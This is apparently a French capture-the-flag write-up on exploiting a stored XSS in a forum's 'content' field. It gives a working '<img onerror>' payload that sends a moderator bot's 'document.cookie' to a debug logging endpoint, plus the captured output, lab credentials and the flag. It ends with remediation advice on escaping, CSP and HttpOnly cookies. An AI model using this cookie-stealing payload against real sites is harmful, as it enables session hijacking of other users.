# Cheminement — XSS stocké (on fait travailler le bot modérateur)

## 1. Le DOM local ne sort rien
Sur le `/forum`, un bandeau annonce qu'un **bot de modération** ouvre chaque nouveau
thread (~1 min). On teste une alerte XSS : elle part bien, mais lire notre propre
`document.cookie` ne donne aucun flag. Normal : **le flag n'est pas dans NOTRE session**,
il est dans celle du bot. Il faut donc un payload qui s'exécute chez le bot et nous
**renvoie** son cookie — pas qui lit le nôtre.

## 2. Le point d'injection (sink)
`POST /forum/new`, champ `content`, est réaffiché **sans échappement** dans la page du
thread (idem pour les commentaires `/forum/<id>/comment`). Un `<img onerror=...>` suffit,
pas besoin de `<script>`.

## 3. Le canal d'exfiltration
`GET /api/collect?c=<data>` est un endpoint de debug laissé par wil : il logge tout ce
qui passe en `?c=` et le ressort sur `GET /api/collect` → `{"captured":[{data,from,ua}]}`.
C'est notre boîte aux lettres pour récupérer ce que le bot nous envoie.
(POST = 405 ; `/api/collect/` avec slash final redirige 307 → sans slash.)

## 4. Le payload
Template literal (backticks) pour éviter tout conflit de quotes dans l'attribut :

    <img src=x onerror="new Image().src=`/api/collect?c=`+encodeURIComponent(document.cookie)">

On le poste connecté (benjamin / azerty). Dès que le bot ouvre le thread, son
navigateur exécute le `onerror` et appelle `/api/collect` avec SON cookie.

## 5. Le flag
    GET /api/collect
    -> captured: [{ data: "...flag=FLAG{...}; session=...",
                    from: "127.0.0.1", ua: "HeadlessChrome/120" }]

Preuve que ça vient bien du bot : `from:127.0.0.1`, `ua:HeadlessChrome/120`, JWT
`login:moderator`, et le cookie **`flag` non-httpOnly** présent dans `document.cookie`.

    Flag : FLAG{xss_st0r3d_1s_n0t_4_f34tur3_w1l}

## Remédiation
- Échapper / encoder tout contenu utilisateur réaffiché (le `content` du forum).
  Idéalement un CSP strict pour bloquer l'exécution inline (`<img onerror>`).
- Mettre les cookies sensibles (`flag`, `session`) en **HttpOnly** : JS ne doit pas
  pouvoir lire `document.cookie`.
- Supprimer l'endpoint de debug `/api/collect` (log d'exfil ouvert) en production.

## Failles et flag
Faille 1 — XSS **stocké** (Cross-Site Scripting)
  `/forum/new` champ `content` (et les commentaires) réaffiché sans échappement →
  exécuté par le bot modérateur (HeadlessChrome) qui ouvre chaque thread.

Faille 2 — Log d'exfiltration ouvert (Security Misconfiguration)
  `/api/collect?c=` logge tout et le ressort sur `GET /api/collect` : canal de vol
  du cookie `flag` du bot. (Aggravé par les cookies non-HttpOnly.)

Flag : FLAG{xss_st0r3d_1s_n0t_4_f34tur3_w1l}
